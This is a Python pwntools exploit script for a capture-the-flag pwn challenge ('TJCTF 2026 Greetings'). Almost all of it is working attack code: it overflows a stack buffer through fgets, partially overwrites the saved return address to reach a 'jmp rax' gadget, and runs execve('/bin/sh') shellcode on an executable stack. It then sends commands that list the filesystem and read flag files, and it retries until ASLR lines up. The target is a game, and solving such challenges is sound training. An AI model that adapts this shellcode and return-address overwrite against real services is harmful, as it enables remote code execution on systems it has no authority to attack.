#!/usr/bin/env python3
"""
TJCTF 2026 - pwn/Greetings (nc tjc.tf 31373)

Bug: BOF in greetUser via fgets(uname[64], uname_size+2, stdin) where uname_size is user-int.
Protections: PIE, Partial RELRO, NO canary, GNU_STACK = RWX (executable stack).

Trick — partial-overwrite 1 byte of saved RIP:
  - saved RIP at function entry = main+9 = pie+0x1089.
  - We want saved RIP = pie+0x10df (`jmp rax`).
  - Their 8-byte LE encoding differs only in byte 0: 0x89 vs 0xdf.
  - fgets terminates input with NULL — placing NULL at saved-RIP byte 1 (=0x00 original).
    => Byte 0 = our 0xdf, byte 1 = NULL (matches original), bytes 2-7 untouched.

After fgets returns, rax = uname pointer (return value).
  - cmp / je / add / pop / ret do not touch rax.
  - We make uname[0] != '@' (shellcode opcode != 0x40) so the printf branch is skipped.
  - Final `ret` → `jmp rax` → executes shellcode at uname (stack RWX).

Stack frame:
  uname[64]            at rsp+0x10..rsp+0x4F
  saved rbx (8 bytes)  at rsp+0x50..rsp+0x57
  saved RIP (8 bytes)  at rsp+0x58..rsp+0x5F
Offset of saved RIP from start of uname = 72.
"""
import sys
from pwn import process, remote, context, PTY

context.arch = "amd64"

REMOTE = ("tjc.tf", 31373)

# execve("/bin/sh", NULL, NULL) — 28 bytes, no '\n' (0x0a), first byte 0x48 != '@'
SHELLCODE = bytes.fromhex(
    "4831f6"                    # xor    rsi, rsi
    "56"                        # push   rsi
    "48bf2f62696e2f2f7368"      # mov    rdi, 0x68732f2f6e69622f
    "57"                        # push   rdi
    "54"                        # push   rsp
    "5f"                        # pop    rdi
    "6a3b"                      # push   0x3b
    "58"                        # pop    rax
    "99"                        # cdq
    "0f05"                      # syscall
)


def make_payload():
    sc = SHELLCODE
    assert b"\n" not in sc, "shellcode contains newline"
    assert sc[0] != ord("@"), "shellcode starts with '@'"

    # 72 bytes of buf (uname[64] + saved-rbx[8]) + 1 byte for saved-RIP LSB
    pad = b"\x90" * (72 - len(sc))         # NOP-sled then no-ops thru saved rbx
    return sc + pad + b"\xdf"              # 0xdf -> partial overwrite to pie+0x10df


def one_attempt(io):
    payload = make_payload()
    io.sendlineafter(b"username: ", b"72")  # fgets size = 74; reads up to 73 chars
    io.recvuntil(b"@): ")
    io.send(payload)                        # exactly 73 bytes, NO newline
    # If exploit worked, /bin/sh is now waiting for input on stdin
    io.sendline(b"echo PWN_$(id -un); pwd; ls -la /; ls -la /srv 2>/dev/null; find / -name 'flag*' 2>/dev/null; cat /flag* /srv/flag* /app/flag* ./flag* 2>/dev/null")
    try:
        data = b""
        for _ in range(6):
            data += io.recv(timeout=1.5)
    except EOFError:
        pass
    return data


def pwn_loop(remote_args, max_tries=80):
    """1/16 probability per connection (ASLR nibble must be 0xF) — retry until win."""
    for i in range(max_tries):
        try:
            if remote_args:
                io = remote(*remote_args)
            else:
                io = process(["./ld-linux-x86-64.so.2", "--library-path", ".", "./greetings"],
                             stdin=PTY, stdout=PTY)
            data = one_attempt(io)
            if data and (b"PWN_" in data or b"tjctf{" in data):
                print(f"[+] win on attempt {i+1}")
                print(data.decode(errors="replace"))
                return True
        except Exception as e:
            pass
        finally:
            try: io.close()
            except: pass
    print(f"[-] no win in {max_tries} attempts")
    return False


if __name__ == "__main__":
    remote_args = REMOTE if "remote" in sys.argv else None
    pwn_loop(remote_args)
